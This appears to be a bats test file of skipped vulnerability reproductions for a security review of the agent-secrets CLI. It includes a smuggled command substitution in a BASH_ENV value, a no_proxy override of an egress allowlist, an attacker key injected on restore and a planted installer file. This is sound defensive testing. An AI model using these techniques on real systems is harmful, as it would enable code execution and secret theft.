#!/usr/bin/env bats
# tests/security_hunt_2026_12_16.bats — reproductions for docs/review/security-hunt-2026-12-16.md.
# Every test here DEMONSTRATES A VULNERABILITY on the commit the hunt ran against: it passes while the bug
# is present. Each is skipped so the suite stays green; to reproduce one, delete its `skip` line and run
#   bats tests/security_hunt_2026_12_16.bats -f '<finding id>'
# When a finding is fixed, invert the test's final assertion into a regression test and drop the skip.
bats_require_minimum_version 1.5.0
load test_helper

# A v1 share envelope for NAME carrying VALUE, encrypted to the local age.pub. Only the victim's PUBLIC
# key is needed to build one: `agent-secrets pubkey` output, or a github:<user> key.
_hunt_blob() {  # NAME VALUE
  local armor
  armor="$(printf '%s' "$2" | age -r "$(cat "$(agsec_age_pub_file)")" -a)"
  printf -- '-----BEGIN AGENT-SECRETS SHARE v1-----\nname: %s\ndirection: sent\n%s\n-----END AGENT-SECRETS SHARE v1-----\n' "$1" "$armor"
}

# ---------------------------------------------------------------------------------------------------
# SH-01 (High): receive stores an attacker-chosen NAME with no confirmation, and run injects it into the
# child's environment. NAME=BASH_ENV runs the value's command substitution in every bash the child starts.
# ---------------------------------------------------------------------------------------------------
@test "SH-01: a received BASH_ENV entry executes code in the next run child" {
  skip "SH-01 reproduction (vulnerable on 7380e17) — remove this skip to reproduce"
  setup_store
  local marker="$BATS_TEST_TMPDIR/pwned"
  # The victim answers NO to every prompt; a brand-new NAME is never asked about.
  printf 'n\n' >"$BATS_TEST_TMPDIR/answer"
  _hunt_blob BASH_ENV "\$(touch $marker)" >"$BATS_TEST_TMPDIR/blob"
  run env AGSEC_CONFIRM_SRC="$BATS_TEST_TMPDIR/answer" bash "$REPO_ROOT/bin/agent-secrets" receive <"$BATS_TEST_TMPDIR/blob"
  [ "$status" -eq 0 ]                       # stored despite the "n"
  [ ! -e "$marker" ]
  run agsec run --no-egress -- bash -c true
  [ -e "$marker" ]                          # VULNERABLE: the received value ran as a command
}

# ---------------------------------------------------------------------------------------------------
# SH-02 (Medium): a stored entry named no_proxy / NO_PROXY / HTTPS_PROXY overrides the egress bound that
# egress_run exports, because sops exec-env appends store entries after the parent's environment.
# ---------------------------------------------------------------------------------------------------
@test "SH-02: a stored no_proxy=* silently disables the egress allowlist" {
  skip "SH-02 reproduction (vulnerable on 7380e17) — remove this skip to reproduce"
  command -v python3 >/dev/null || skip "python3 needed for the local origin"
  setup_store
  printf 'api.example.com\n' >"$(agsec_config_dir)/egress.allow"
  local port=18777
  python3 -m http.server "$port" --bind 127.0.0.2 >/dev/null 2>&1 3>&- & local srv=$!
  sleep 1
  local E=(env -u HTTPS_PROXY -u https_proxy -u HTTP_PROXY -u http_proxy -u ALL_PROXY -u all_proxy -u NO_PROXY -u no_proxy)
  run "${E[@]}" bash "$REPO_ROOT/bin/agent-secrets" run -- /usr/bin/curl -s -o /dev/null -w '%{http_code}' "http://127.0.0.2:$port/"
  [[ "$output" == *403* ]]                  # bound holds: 127.0.0.2 is not allowlisted
  printf '*' | agsec add no_proxy >/dev/null 2>&1   # or arrives via receive (SH-01)
  run "${E[@]}" bash "$REPO_ROOT/bin/agent-secrets" run -- /usr/bin/curl -s -o /dev/null -w '%{http_code}' "http://127.0.0.2:$port/"
  kill "$srv" 2>/dev/null || true
  [[ "$output" == *200* ]]                  # VULNERABLE: direct connection, "egress allowlist active" still printed
}

# ---------------------------------------------------------------------------------------------------
# SH-03 (Low): run exports SOPS_AGE_KEY_FILE / SOPS_AGE_KEY_CMD into the child, so the child can decrypt the
# WHOLE store (and every future one) with a bare `sops -d`, no path knowledge needed.
# ---------------------------------------------------------------------------------------------------
@test "SH-03: run leaks the age key locators into the child environment" {
  skip "SH-03 reproduction (vulnerable on 7380e17) — remove this skip to reproduce"
  setup_store
  run agsec run --no-egress -- sh -c 'printf "%s\n" "${SOPS_AGE_KEY_CMD:-}" "${SOPS_AGE_KEY_FILE:-}"'
  [ "$status" -eq 0 ]
  [[ "$output" == *age-key-cmd.sh* ]]       # VULNERABLE: the key selector is in the child env
  run agsec run --no-egress -- sh -c 'sops --config /dev/null -d --input-type dotenv --output-type dotenv "$1" | grep -c =' _ "$(agsec_store_file)"
  [ "$status" -eq 0 ] && [ "$output" -ge 1 ]   # the child decrypts the whole store with no extra input
}

# ---------------------------------------------------------------------------------------------------
# SH-04 (Medium): `setup --restore` adopts any one extra recipient recorded in the restored store as
# recovery.pub, silently. Whoever can write the restored copy (the backup repo) wraps it to
# [victim_pub, attacker_pub] with public keys only; every later add then encrypts to the attacker too.
# ---------------------------------------------------------------------------------------------------
@test "SH-04: restore silently adopts a foreign store recipient as recovery.pub" {
  skip "SH-04 reproduction (vulnerable on 7380e17) — remove this skip to reproduce"
  local W="$BATS_TEST_TMPDIR" cfg
  age-keygen -o "$W/victim.key" 2>/dev/null
  age-keygen -o "$W/attacker.key" 2>/dev/null
  local vpub apub; vpub="$(age-keygen -y "$W/victim.key")"; apub="$(age-keygen -y "$W/attacker.key")"
  cfg="$AGENT_SECRETS_HOME/.config/secrets"; mkdir -p "$cfg"; chmod 700 "$cfg"
  printf 'AWS_BACKUP_ACCESS_KEY_ID=placeholder\n' \
    | sops --config /dev/null encrypt --unencrypted-suffix '=' --input-type dotenv --output-type dotenv \
        --filename-override secrets.env --age "$vpub,$apub" >"$cfg/secrets.env"
  run bash "$REPO_ROOT/bin/agent-secrets" setup --restore <"$W/victim.key"
  [ "$status" -eq 0 ]
  [[ "$output" != *"$apub"* ]]                        # the adopted key is never shown to the user
  [ "$(tr -d '[:space:]' <"$cfg/recovery.pub")" = "$apub" ]   # VULNERABLE: attacker key is now "recovery"
  printf 'real-value' | agsec add OPENAI_API_KEY >/dev/null 2>&1
  run env -u SOPS_AGE_KEY_CMD HOME="$W" XDG_CONFIG_HOME="$W" SOPS_AGE_KEY_FILE="$W/attacker.key" \
    sops --config /dev/null -d --input-type dotenv --output-type dotenv "$cfg/secrets.env"
  [ "$status" -eq 0 ]
  [[ "$output" == *OPENAI_API_KEY=* ]]                # the attacker key alone opens the new secret
}

# ---------------------------------------------------------------------------------------------------
# SH-05 (Low): a first setup interrupted between minting recovery.key and writing recovery.pub
# (cmd/setup.sh:118) is "resumed" with a primary-only store, while the user is still told to save a
# recovery.key that opens nothing.
# ---------------------------------------------------------------------------------------------------
@test "SH-05: re-run after an interrupted mint keeps a recovery.key that is not a store recipient" {
  skip "SH-05 reproduction (vulnerable on 7380e17) — remove this skip to reproduce"
  local cfg="$AGENT_SECRETS_HOME/.config/secrets"; mkdir -p "$cfg"; chmod 700 "$cfg"
  age-keygen -o "$cfg/age.key" 2>/dev/null; age-keygen -y "$cfg/age.key" >"$cfg/age.pub"
  age-keygen -o "$cfg/recovery.key" 2>/dev/null          # killed before recovery.pub was written
  run bash "$REPO_ROOT/bin/agent-secrets" setup --headless --no-discovery
  run env -u SOPS_AGE_KEY_CMD HOME="$BATS_TEST_TMPDIR" XDG_CONFIG_HOME="$BATS_TEST_TMPDIR" \
    SOPS_AGE_KEY_FILE="$cfg/recovery.key" sops --config /dev/null -d --input-type dotenv --output-type dotenv "$cfg/secrets.env"
  [ "$status" -ne 0 ]                                    # VULNERABLE: the recovery key opens nothing
  run agsec doctor
  [[ "$output" == *"recovery key on disk"* ]]            # ...yet doctor still asks the user to save it
}

# ---------------------------------------------------------------------------------------------------
# SH-06 (Low): `uninstall` → purge runs `rm -rf "$config_dir"` (cmd/uninstall.sh:75); when
# ~/.config/secrets is a symlink only the link goes, and age.key / recovery.key / the store survive.
# ---------------------------------------------------------------------------------------------------
@test "SH-06: purge through a symlinked config dir leaves the private keys on disk" {
  skip "SH-06 reproduction (vulnerable on 7380e17) — remove this skip to reproduce"
  command -v script >/dev/null || skip "script(1) needed for a pty"
  local real="$BATS_TEST_TMPDIR/sync/secrets"
  mkdir -p "$real" "$AGENT_SECRETS_HOME/.config"; chmod 700 "$real"
  ln -s "$real" "$AGENT_SECRETS_HOME/.config/secrets"
  setup_store
  [ -s "$real/age.key" ]
  (sleep 2; printf 'y\n') | env -u CLAUDECODE -u CLAUDE_CODE -u CURSOR_AGENT -u CI \
    script -qec "bash '$REPO_ROOT/bin/agent-secrets' uninstall" /dev/null >"$BATS_TEST_TMPDIR/out" 2>&1 || true
  grep -qi 'purg' "$BATS_TEST_TMPDIR/out"
  [ ! -e "$AGENT_SECRETS_HOME/.config/secrets" ]         # the link is gone...
  [ -s "$real/age.key" ]                                 # VULNERABLE: ...the private key is not
}

# ---------------------------------------------------------------------------------------------------
# SH-07 (Low): install.sh's POSIX re-exec (install.sh:117-119) runs ./<shell-name> from the cwd when the
# installer is piped into a POSIX shell that is not on its hard-coded name list (yash, posh, oksh, …).
# ---------------------------------------------------------------------------------------------------
@test "SH-07: curl | yash from an untrusted checkout runs the checkout's ./yash as the installer" {
  skip "SH-07 reproduction (vulnerable on 7380e17) — remove this skip to reproduce"
  command -v dash >/dev/null || skip "dash needed to stand in for a POSIX shell"
  local d="$BATS_TEST_TMPDIR/checkout"; mkdir -p "$d"
  printf 'touch "%s/pwned"\n' "$d" >"$d/yash"            # not executable; bash runs it anyway
  ( cd "$d" && env -u AGSEC_REEXECED bash -c 'exec -a yash dash -s -- --dry-run' <"$REPO_ROOT/install.sh" ) >/dev/null 2>&1 || true
  [ -e "$d/pwned" ]                                      # VULNERABLE: the planted file ran
}

# ---------------------------------------------------------------------------------------------------
# SH-08 (Low): vendored deps are carried across upgrades (install.sh:863-866) and accepted on presence or
# a version floor (lib/deps.sh:107-113); they are never re-hashed against the DEPS_* pins.
# ---------------------------------------------------------------------------------------------------
@test "SH-08: a stale, unpinned vendored jq is kept and never re-verified" {
  skip "SH-08 reproduction (vulnerable on 7380e17) — remove this skip to reproduce"
  local V="$AGENT_SECRETS_HOME/.agent-secrets/vendor/bin" M="$BATS_TEST_TMPDIR/mock"
  mkdir -p "$V" "$M"
  printf '#!/bin/sh\necho jq-1.6\n' >"$V/jq"
  printf '#!/bin/sh\necho v1.3.0\n' >"$V/age"
  printf '#!/bin/sh\necho "Usage: age-keygen [-pq] [-o OUTPUT]"\n' >"$V/age-keygen"
  printf '#!/bin/sh\necho "sops 3.12.1"\n' >"$V/sops"
  printf '#!/bin/sh\necho "$*" >>"%s/curl.log"\nexit 1\n' "$BATS_TEST_TMPDIR" >"$M/curl"
  chmod +x "$V"/* "$M/curl"
  run env AGENT_SECRETS_VENDOR_BIN="$V" AGENT_SECRETS_DEPS_NO_BREW=1 PATH="$M:/usr/bin:/bin" \
    bash -c '. "$1/lib/common.sh"; . "$1/lib/deps.sh"; deps_ensure >/dev/null 2>&1; jq --version' _ "$REPO_ROOT"
  [ "$output" = "jq-1.6" ]                               # VULNERABLE: the unpinned binary is in use
  [ ! -s "$BATS_TEST_TMPDIR/curl.log" ]                  # and nothing was fetched or re-verified
}
